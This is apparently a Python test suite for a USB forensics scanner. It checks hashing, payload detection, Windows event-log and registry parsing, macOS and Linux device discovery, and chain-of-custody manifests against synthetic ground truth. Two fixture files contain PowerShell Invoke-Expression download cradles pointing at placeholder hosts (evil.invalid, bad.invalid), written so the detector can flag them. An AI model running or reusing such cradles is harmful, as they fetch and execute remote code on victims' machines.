"""
NIST CFTT-Style Ground-Truth Forensic Validation Suite for AegisUSB.

Verifies deterministic, 100%-accurate recovery against known synthetic
ground-truth evidence across Windows, Linux, and macOS pipelines:
  - File SHA-256 hashes, PE compile times, VBA macros, & quarantine integrity
  - SetupAPI, EVTX (DriverFrameworks, Partition, Security), MountPoints2, LNK, Prefetch, & USN
  - Chain-of-Custody manifest SHA-256 verification & SQLite CaseManager persistence
  - macOS SPUSBDataType JSON, diskutil plist, unified log JSON, & networksetup
  - Linux journalctl, lsblk, POSIX mounts, & recently-used.xbel

Run with: python -m scanner.tests.test_forensics_groundtruth
"""
from contextlib import closing
import hashlib
import json
import os
import plistlib
import sqlite3
import struct
import sys
import tempfile
import unittest
import zipfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from scanner.core.case_manager import CaseManager
from scanner.core.custody import ChainOfCustodyManifest, sha256_file
from scanner.core.device import USBDevice
from scanner.core.fingerprint import FingerprintService
from scanner.core.risk import RiskEngine
from scanner.engines.baseline import LinuxDiscovery
from scanner.engines.forensics import FileForensics
from scanner.engines.macos import MacOSDiscovery
from scanner.engines.network import NetworkIntelEngine
from scanner.engines.payload import PayloadDetector
from scanner.engines.win_artifacts import WindowsArtifactParser
from scanner.engines.win_user_artifacts import WindowsUserArtifactAnalyzer
from scanner.rules.engine import ThreatRuleEngine
from scanner.tests.test_suite import _build_test_lnk
from scanner.ui.renderer import Renderer


def _make_pe32_bytes(compile_ts: int = 1700000000) -> bytes:
    dos = bytearray(0x40)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x40)
    coff = b"PE\x00\x00" + struct.pack("<HHIIIHH", 0x014C, 1, compile_ts, 0, 0, 0xE0, 0x0102)
    opt = bytearray(0xE0)
    struct.pack_into("<H", opt, 0, 0x10B)
    return bytes(dos) + coff + bytes(opt)


class TestForensicGroundTruth(unittest.TestCase):

    def test_windows_ground_truth_forensic_recovery(self):
        with tempfile.TemporaryDirectory() as case_dir, tempfile.TemporaryDirectory() as usb_dir:
            # 1. Ground-truth USB files with known SHA-256 digests
            clean_bytes = b"Quarterly financial notes - benign.\n"
            ps1_bytes = b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.invalid/p')"
            pe_bytes = _make_pe32_bytes(1700000000)

            files_spec = {
                "readme.txt": (clean_bytes, False),
                "dropper.ps1": (ps1_bytes, True),
                "payload.exe": (pe_bytes, True),
            }
            expected_hashes = {}
            for fname, (data, _) in files_spec.items():
                fpath = os.path.join(usb_dir, fname)
                with open(fpath, "wb") as fh:
                    fh.write(data)
                expected_hashes[fname] = hashlib.sha256(data).hexdigest()

            docm_path = os.path.join(usb_dir, "invoice.docm")
            with zipfile.ZipFile(docm_path, "w") as zf:
                zf.writestr("word/vbaProject.bin", b"\x00AutoOpen\x00CreateObject\x00")
            with open(docm_path, "rb") as fh:
                expected_hashes["invoice.docm"] = hashlib.sha256(fh.read()).hexdigest()

            # 2. Ground-truth device + artifacts
            dev = USBDevice(
                vendor_id="0951",
                product_id="1665",
                serial_number="GT-KINGSTON-001",
                friendly_name="Kingston DataTraveler 2.0",
                vendor_name="Kingston Technology",
                device_class="Mass Storage",
                device_type="Storage",
                drive_letter=usb_dir,
                case_id="AEGIS-GT-2026",
            )

            # FileForensics + PayloadDetector
            q_dir = os.path.join(case_dir, "quarantine")
            ff = FileForensics(quarantine_dir=q_dir)
            ff.process(dev)
            PayloadDetector().process(dev)

            by_name = {r["filename"]: r for r in dev.file_forensics}
            self.assertEqual(set(by_name.keys()), {"readme.txt", "dropper.ps1", "payload.exe", "invoice.docm"})
            for fname, digest in expected_hashes.items():
                self.assertEqual(by_name[fname]["sha256"], digest)
            self.assertFalse(by_name["readme.txt"]["suspicious"])
            self.assertTrue(by_name["dropper.ps1"]["suspicious"])
            self.assertTrue(by_name["payload.exe"]["suspicious"])
            self.assertTrue(by_name["invoice.docm"]["suspicious"])
            self.assertEqual(by_name["payload.exe"]["pe_info"]["compile_time_utc"], "2023-11-14T22:13:20+00:00")

            # MountPoints2 + LNK + Prefetch + USN
            vol_guid = "{dead1111-2222-3333-4444-555566667777}"
            user_ana = WindowsUserArtifactAnalyzer()
            user_ana.correlate_mountpoints2(
                [dev],
                mounted_volumes={vol_guid: "\\??\\usbstor#disk#gt-kingston-001&0"},
                sid_to_guids={"S-1-5-21-999": [vol_guid]},
                sid_to_user={"S-1-5-21-999": "forensic_user"},
            )
            user_ana.apply_lnk_records([dev], [{
                "lnk_name": "payroll.lnk",
                "local_base_path": f"{usb_dir}\\payroll.xlsx",
                "drive_type": 2,
                "is_removable": True,
                "volume_serial": "89ABCDEF",
                "volume_label": "EXFIL_USB",
                "arguments": "",
                "machine_id": "TARGET-WS",
            }])
            user_ana.apply_prefetch_references([dev], [{
                "pf": "PAYLOAD.EXE-11223344.pf",
                "volume_guid": vol_guid,
                "path": "PAYLOAD.EXE",
            }])
            usn_alert = user_ana.parse_usn_journal_lines(
                [f'{i},"secret_{i}.pdf",0x80000100,File Create | Data Extend,2026-11-05 14:10:00' for i in range(28)],
                "E:",
            )
            dev.properties.setdefault("exfiltration_alerts", []).append(usn_alert)

            # SetupAPI + DriverFrameworks + Partition 1006 + Security 6416/4663
            art = WindowsArtifactParser()
            setup_recs = art.parse_setupapi_lines([
                ">>>  [Device Install (Hardware initiated) - USB\\VID_0951&PID_1665\\GT-KINGSTON-001]",
                ">>>  Section start 2026/11/01 08:30:00.000",
            ])
            df_recs = art.parse_driver_frameworks_xml("""<Events>
              <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
                <System><EventID>2003</EventID><TimeCreated SystemTime="2026-11-05T14:00:00.000Z"/></System>
                <UserData><UMDFHostAdd><InstanceId>USB\\VID_0951&amp;PID_1665\\GT-KINGSTON-001</InstanceId></UMDFHostAdd></UserData>
              </Event>
              <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
                <System><EventID>2100</EventID><TimeCreated SystemTime="2026-11-05T14:22:10.000Z"/></System>
                <UserData><UMDFHostRemove><InstanceId>USB\\VID_0951&amp;PID_1665\\GT-KINGSTON-001</InstanceId></UMDFHostRemove></UserData>
              </Event>
            </Events>""")
            part_recs = art.parse_partition_diagnostic_xml("""<Events>
              <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
                <System><EventID>1006</EventID><TimeCreated SystemTime="2026-11-05T14:00:02.000Z"/></System>
                <EventData>
                  <Data Name="SerialNumber">GT-KINGSTON-001</Data>
                  <Data Name="Capacity">64424509440</Data>
                  <Data Name="PartitionStyle">1</Data>
                </EventData>
              </Event>
            </Events>""")
            sec_recogs, _ = art.parse_security_events_xml("""<Events>
              <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
                <System><EventID>6416</EventID><TimeCreated SystemTime="2026-11-05T14:00:01.000Z"/></System>
                <EventData>
                  <Data Name="SubjectUserName">forensic_user</Data>
                  <Data Name="DeviceId">USB\\VID_0951&amp;PID_1665\\GT-KINGSTON-001</Data>
                </EventData>
              </Event>
            </Events>""")

            art.enrich_devices(
                [dev],
                setupapi_records=setup_recs,
                df_records=df_recs,
                part_records=part_recs,
                sec_recognitions=sec_recogs,
                sec_writes=[],
                query_live_logs=False,
            )

            ThreatRuleEngine().process(dev)
            dev.risk_level = RiskEngine.assess_risk(dev)
            dev.evidence_hash = FingerprintService.calculate_evidence_hash(dev)

            self.assertEqual(dev.size, "60.0 GB")
            self.assertEqual(dev.properties["partition_style"], "GPT")
            self.assertEqual(dev.properties["confidence_score"], 100)
            self.assertEqual(dev.risk_level, "Critical")
            self.assertIn("forensic_user", dev.properties["users"])
            self.assertEqual(dev.last_removed.isoformat(), "2026-11-05T14:22:10+00:00")

            # Persist DB, HTML report, & Chain-of-Custody Manifest
            db_path = os.path.join(case_dir, ".aegisusb_case.db")
            cm = CaseManager(db_path=db_path)
            cm.record_scan([dev], case_id="AEGIS-GT-2026", examiner="gt_examiner")

            html_path = os.path.join(case_dir, "report.html")
            with open(html_path, "w", encoding="utf-8") as hf:
                hf.write(Renderer.render_html([dev], case_id="AEGIS-GT-2026", examiner="gt_examiner"))

            manifest = ChainOfCustodyManifest(case_id="AEGIS-GT-2026", examiner="gt_examiner", case_dir=case_dir)
            manifest.set_devices([dev])
            manifest.add_artifact("sqlite_db", db_path)
            manifest.add_artifact("html_report", html_path)
            manifest_path = os.path.join(case_dir, "case_manifest.json")
            manifest.write(manifest_path)

            with open(manifest_path, encoding="utf-8") as mf:
                mdata = json.load(mf)
            self.assertEqual(mdata["devices"][0]["evidence_hash"], dev.evidence_hash)
            art_map = {a["kind"]: a["sha256"] for a in mdata["artifacts"]}
            self.assertEqual(art_map["html_report"], sha256_file(html_path))
            self.assertEqual(art_map["sqlite_db"], sha256_file(db_path))

            with closing(sqlite3.connect(db_path)) as conn:
                stored_cnt = conn.execute(
                    "SELECT COUNT(*) FROM forensic_artifacts WHERE device_serial=?",
                    ("GT-KINGSTON-001",),
                ).fetchone()[0]
            self.assertEqual(stored_cnt, 3)  # 3 suspicious files; readme.txt excluded

    def test_macos_spusb_diskutil_unified_log_and_network(self):
        md = MacOSDiscovery()
        spusb_payload = [{
            "_name": "USB31Bus",
            "_items": [
                {
                    "_name": "Teensyduino Composite",
                    "vendor_id": "0x16c0 (VOTI)",
                    "product_id": "0x0486",
                    "serial_num": "TEENSY99",
                    "bcd_device": "2.77",
                    "Media": [{
                        "size_in_bytes": 16106127360,
                        "volumes": [{"mount_point": "/Volumes/TEENSY_DISK", "file_system": "MS-DOS FAT32"}],
                    }],
                    "_items": [{"_name": "HID Keyboard"}],
                },
                {
                    "_name": "USB 10/100/1000 LAN",
                    "vendor_id": "0x0bda",
                    "product_id": "0x8153",
                    "serial_num": "MAC-NET-01",
                    "manufacturer": "Realtek",
                },
            ],
        }]
        devs = md._parse_spusb_items(spusb_payload)
        self.assertEqual(len(devs), 2)
        teensy = [d for d in devs if d.serial_number == "TEENSY99"][0]
        self.assertEqual(teensy.vendor_id, "16c0")
        self.assertEqual(teensy.drive_letter, "/Volumes/TEENSY_DISK")
        self.assertEqual(teensy.size, "15.0 GB")
        self.assertIn("badusb_alert", teensy.properties)
        self.assertTrue(teensy.properties.get("microcontroller_vid"))

        plist_bytes = plistlib.dumps({
            "MountPoint": "/Volumes/TEENSY_DISK",
            "VolumeName": "TEENSY_DISK",
            "TotalSize": 16106127360,
            "FilesystemName": "MS-DOS FAT32",
            "Bootable": True,
            "RemovableMedia": True,
        })
        pinfo = md._parse_diskutil_plist_bytes(plist_bytes)
        self.assertTrue(pinfo["bootable"])
        self.assertEqual(pinfo["size_human"], "15.0 GB")

        hist = md._parse_unified_log_json([
            {"timestamp": "2026-12-16 14:20:05.000000+0530", "eventMessage": "AppleUSBHostDevice: idVendor=0x16c0 idProduct=0x0486 serial=TEENSY99 enumerated"},
            {"timestamp": "2026-12-16 14:25:05.000000+0530", "eventMessage": "AppleUSBHostDevice: idVendor=0x16c0 idProduct=0x0486 serial=TEENSY99 terminated"},
        ])
        self.assertEqual(len(hist), 1)
        self.assertIsNotNone(hist[0].first_connect)
        self.assertIsNotNone(hist[0].last_removed)

        net_dev = [d for d in devs if d.serial_number == "MAC-NET-01"][0]
        self.assertEqual(net_dev.device_class, "Network Adapter")
        hw_ports = (
            "Hardware Port: Wi-Fi\nDevice: en0\n\n"
            "Hardware Port: USB 10/100/1000 LAN\nDevice: en5\n"
        )
        self.assertEqual(NetworkIntelEngine._parse_macos_hardwareports(hw_ports, net_dev), "en5")

    def test_linux_ground_truth_discovery_and_payload(self):
        ld = LinuxDiscovery()
        with tempfile.TemporaryDirectory() as usb_dir, tempfile.TemporaryDirectory() as q_dir, tempfile.NamedTemporaryFile(
            suffix=".xbel", delete=False, mode="w", encoding="utf-8"
        ) as xf:
            with open(os.path.join(usb_dir, "steal.ps1"), "w", encoding="utf-8") as pf:
                pf.write("Invoke-Expression (DownloadString 'http://bad.invalid')")
            xf.write('<xbel><bookmark href="file:///media/analyst/USB/steal.ps1"/></xbel>')
            xbel_path = xf.name
            xf.close()

            try:
                hist = ld._parse_kernel_logs([
                    "2026-12-15T09:00:00+00:00 host kernel: usb 1-3: New USB device found, idVendor=0781, idProduct=5583, bcdDevice= 1.00",
                    "2026-12-15T09:00:00+00:00 host kernel: usb 1-3: Product: Ultra",
                    "2026-12-15T09:00:00+00:00 host kernel: usb 1-3: Manufacturer: SanDisk",
                    "2026-12-15T09:00:00+00:00 host kernel: usb 1-3: SerialNumber: LN-GT-001",
                ])
                self.assertEqual(len(hist), 1)
                d = hist[0]
                ld._apply_lsblk_json({
                    "blockdevices": [{
                        "name": "sdc",
                        "tran": "usb",
                        "serial": "LN-GT-001",
                        "size": 32212254720,
                        "children": [{"name": "sdc1", "mountpoints": [usb_dir], "fstype": "exfat"}],
                    }]
                }, [d])
                PayloadDetector().process(d)
                FileForensics(quarantine_dir=q_dir).process(d)
                self.assertEqual(len(d.file_forensics), 1)
                self.assertTrue(d.file_forensics[0]["suspicious"])
                d.drive_letter = "/media/analyst/USB"
                ld._scan_recently_used([d], xbel_paths=[xbel_path])
                self.assertIn("/media/analyst/USB/steal.ps1", d.properties.get("recent_files", []))
                self.assertTrue(any("steal.ps1" in str(a) for a in d.payload_alerts))
            finally:
                if os.path.exists(xbel_path):
                    os.unlink(xbel_path)


if __name__ == "__main__":
    unittest.main(verbosity=2)
